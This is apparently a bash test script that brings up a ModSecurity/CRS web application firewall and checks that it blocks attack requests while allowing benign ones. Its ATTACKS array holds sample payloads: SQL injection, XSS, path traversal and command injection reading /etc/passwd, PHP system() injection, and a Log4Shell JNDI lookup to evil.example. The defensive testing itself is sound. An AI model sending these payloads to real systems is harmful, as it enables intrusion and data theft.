#!/usr/bin/env bash
# portcullis WAF proof: bring up the CRS/ModSecurity WAF in front of the origin,
# then assert that every attack request is BLOCKED (403) and every benign
# request is ALLOWED (200). A WAF that blocks everything, or nothing, is useless;
# this proves it separates the two.
#
# No host port is published: the test client runs as a container on the compose
# network and reaches the WAF by service name. That avoids host-port collisions
# and matches how the WAF sits in front of an upstream.
set -uo pipefail

cd "$(dirname "$0")/.." || exit 1
COMPOSE=(docker compose)
CURL_IMG=curlimages/curl:8.11.1

cleanup() { "${COMPOSE[@]}" down -v --remove-orphans >/dev/null 2>&1 || true; }
trap cleanup EXIT

declare -A ATTACKS=(
  ["SQLi"]="/?id=1%27%20OR%20%271%27%3D%271%20--%20"
  ["XSS"]="/?q=%3Cscript%3Ealert(1)%3C/script%3E"
  ["path-traversal"]="/?file=../../../../etc/passwd"
  ["command-injection"]="/?cmd=1;cat%20/etc/passwd"
  ["php-injection"]="/?x=%3C?php%20system('id')?%3E"
  ["log4shell"]='/?x=${jndi:ldap://evil.example/a}'
)
BENIGN=(
  "/"
  "/?q=hello%20world"
  "/?page=2&sort=name"
  "/?search=blue+widgets"
)

echo "== building and starting WAF + origin =="
"${COMPOSE[@]}" up -d >/dev/null 2>&1

NET=$(docker inspect -f '{{range $k,$v := .NetworkSettings.Networks}}{{$k}}{{end}}' \
      "$("${COMPOSE[@]}" ps -q waf)")
[[ -n "$NET" ]] || { echo "FAIL: could not resolve compose network"; exit 1; }

# hit the WAF from a client container on the same network
req() {  # $1 extra curl args... ; prints HTTP code
  docker run --rm --network "$NET" "$CURL_IMG" \
    -s -o /dev/null -w '%{http_code}' "$@"
}

echo "== waiting for the WAF to enforce (benign 200 AND a known attack 403) =="
ready=0
for _ in $(seq 1 40); do
  ok=$(req "http://waf:8080/" || true)
  blk=$(req "http://waf:8080/?id=1%27%20OR%20%271%27%3D%271%20--%20" || true)
  if [[ "$ok" == "200" && "$blk" == "403" ]]; then ready=1; break; fi
  sleep 3
done
[[ "$ready" == 1 ]] || { echo "FAIL: WAF never reached enforcing state (benign=$ok attack=$blk)";
  "${COMPOSE[@]}" logs waf | tail -20; exit 1; }

PASS=0; FAIL=0
echo
echo "== attacks (must be BLOCKED with 403) =="
for name in "${!ATTACKS[@]}"; do
  code=$(req "http://waf:8080${ATTACKS[$name]}")
  if [[ "$code" == "403" ]]; then echo "  PASS: $name blocked (403)"; PASS=$((PASS+1))
  else echo "  FAIL: $name NOT blocked (got $code)"; FAIL=$((FAIL+1)); fi
done
code=$(req -A "nikto/2.1.5" "http://waf:8080/")
if [[ "$code" == "403" ]]; then echo "  PASS: scanner User-Agent blocked (403)"; PASS=$((PASS+1))
else echo "  FAIL: scanner User-Agent NOT blocked (got $code)"; FAIL=$((FAIL+1)); fi

echo
echo "== benign (must be ALLOWED with 200) =="
for path in "${BENIGN[@]}"; do
  code=$(req "http://waf:8080$path")
  if [[ "$code" == "200" ]]; then echo "  PASS: $path allowed (200)"; PASS=$((PASS+1))
  else echo "  FAIL: $path blocked (got $code)"; FAIL=$((FAIL+1)); fi
done

echo
echo "=============================================="
echo " portcullis WAF: ${PASS} passed, ${FAIL} failed"
echo "=============================================="
[[ "$FAIL" -eq 0 ]]
